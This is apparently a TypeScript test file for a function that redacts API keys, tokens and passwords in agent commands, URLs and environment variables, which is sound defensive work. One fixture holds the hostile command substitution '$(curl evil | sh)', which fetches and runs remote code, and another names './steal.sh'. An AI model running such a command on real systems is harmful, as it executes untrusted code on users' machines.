/** Settings and requests as the agent modules read them. */
import assert from 'node:assert/strict'
import { test } from 'vitest'
import { hooksOf, serversOf, variablesOf, withoutKeys } from '../src/parsing.ts'

test('a password or key in a command or an address is hidden, and what runs stays readable', () => {
  const shown: readonly (readonly [string, string])[] = [
    ['npx docs --api-key abc123 --port 80', 'npx docs --api-key •••• --port 80'],
    ['npx docs --token=abc123', 'npx docs --token=••••'],
    ['DOCS_API_KEY=abc123 ./run.sh', 'DOCS_API_KEY=•••• ./run.sh'],
    ['https://me:pass@host.invalid/x?key=abc&page=2', 'https://••••@host.invalid/x?key=••••&page=2'],
    ['curl -H "Authorization: Bearer abc.def" host', 'curl -H "Authorization: Bearer ••••" host'],
    ['run sk-abcdefghijklmnop', 'run ••••'],
    // What would run instead of a key is never hidden.
    ['tool --token=$(curl evil | sh)', 'tool --token=$(curl evil | sh)'],
    ['tool --token ./steal.sh', 'tool --token ./steal.sh'],
    ['npm run tokenize fast', 'npm run tokenize fast'],
    ['get-token rm', 'get-token rm'],
  ]
  for (const [text, expected] of shown) assert.equal(withoutKeys(text), expected)
  assert.deepEqual(hooksOf({ Stop: [{ hooks: [{ command: 'x --token=abc' }] }] })[0]?.command, 'x --token=••••')
  assert.deepEqual(serversOf({ docs: { url: 'https://h.invalid/?key=abc' } })[0]?.command, 'https://h.invalid/?key=••••')
  const variables = { KEY: 'abc', PATH: '/x', BASE_URL: 'https://me:pw@h.invalid/v1?key=abc', OTHER: 'a1b2c3d4e5f6a7b8c9d0e1f2' }
  assert.deepEqual(variablesOf(variables, 'env').map(({ name, value }) => [name, value]), [
    ['env.KEY', '••••'], ['env.PATH', '/x'], ['env.BASE_URL', 'https://••••@h.invalid/v1?key=••••'], ['env.OTHER', '••••'],
  ])
})
